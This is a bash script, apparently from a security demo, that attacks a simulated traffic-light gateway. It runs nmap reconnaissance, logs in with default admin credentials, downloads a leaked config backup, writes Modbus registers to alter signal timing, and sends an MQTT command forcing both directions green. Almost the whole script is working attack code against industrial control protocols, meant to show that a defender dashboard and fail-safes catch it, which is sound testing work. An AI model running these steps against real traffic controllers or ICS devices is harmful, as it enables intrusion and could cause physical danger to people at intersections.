#!/usr/bin/env bash
# attack_demo.sh — the scripted attack you (or a judge) run against the gateway.
# Mirrors the 5-minute demo: recon -> break in -> read bait -> Modbus ->
# force the physical conflict. Watch the dashboard on :8080 as it runs.
#
# Usage:  ./attack_demo.sh <gateway-ip>
set -u
HOST="${1:-127.0.0.1}"
HMI="${PS_HMI_PORT:-80}"
MB="${PS_MODBUS_PORT:-502}"
MQ="${PS_MQTT_PORT:-1883}"

say(){ echo; echo "### $* ###"; sleep 1; }

say "1. RECON — fingerprint the device"
command -v nmap >/dev/null && nmap -sV -p "$HMI,$MB,$MQ" "$HOST" || \
  echo "(install nmap for service detection) curl banner:"; \
  curl -sI "http://$HOST:$HMI/" | grep -i server

say "2. BREAK IN — default creds + leaked backup"
curl -s "http://$HOST:$HMI/login" -d "username=admin&password=admin" -o /dev/null -w "login -> %{http_code}\n"
echo "--- /config.bak ---"; curl -s "http://$HOST:$HMI/config.bak"

say "3. MODBUS — read state, change green time, demand a phase"
python3 - "$HOST" "$MB" <<'PY'
import sys
from pymodbus.client import ModbusTcpClient
host, port = sys.argv[1], int(sys.argv[2])
c = ModbusTcpClient(host, port=port); c.connect()
ir = c.read_input_registers(0, 7)
print("  live input regs:", ir.registers if not ir.isError() else ir)
c.write_register(3, 3)   # green time 3s -> clamped to the minimum
c.write_register(2, 1)   # request EW green
print("  wrote green_time=3, requested EW green")
c.close()
PY

say "4. PHYSICAL ATTACK — force both directions green (MQTT)"
echo "Watch the junction: it should drop to FLASHING RED, not crash."
mosquitto_pub -h "$HOST" -p "$MQ" -t junction/cmd -m '{"force":{"ns":"G","ew":"G"}}'
echo "  conflict command sent"

say "5. (containment) try to drive the lights directly — the ACL blocks this"
mosquitto_pub -h "$HOST" -p "$MQ" -t junction/state -m '{"aspects":{"ns":"G","ew":"G"},"in_fault":false}' \
  && echo "  (broker accepted the connection but ACL drops the message)"

echo
echo "Done. Everything you just did is on the defender dashboard, classified and tagged."
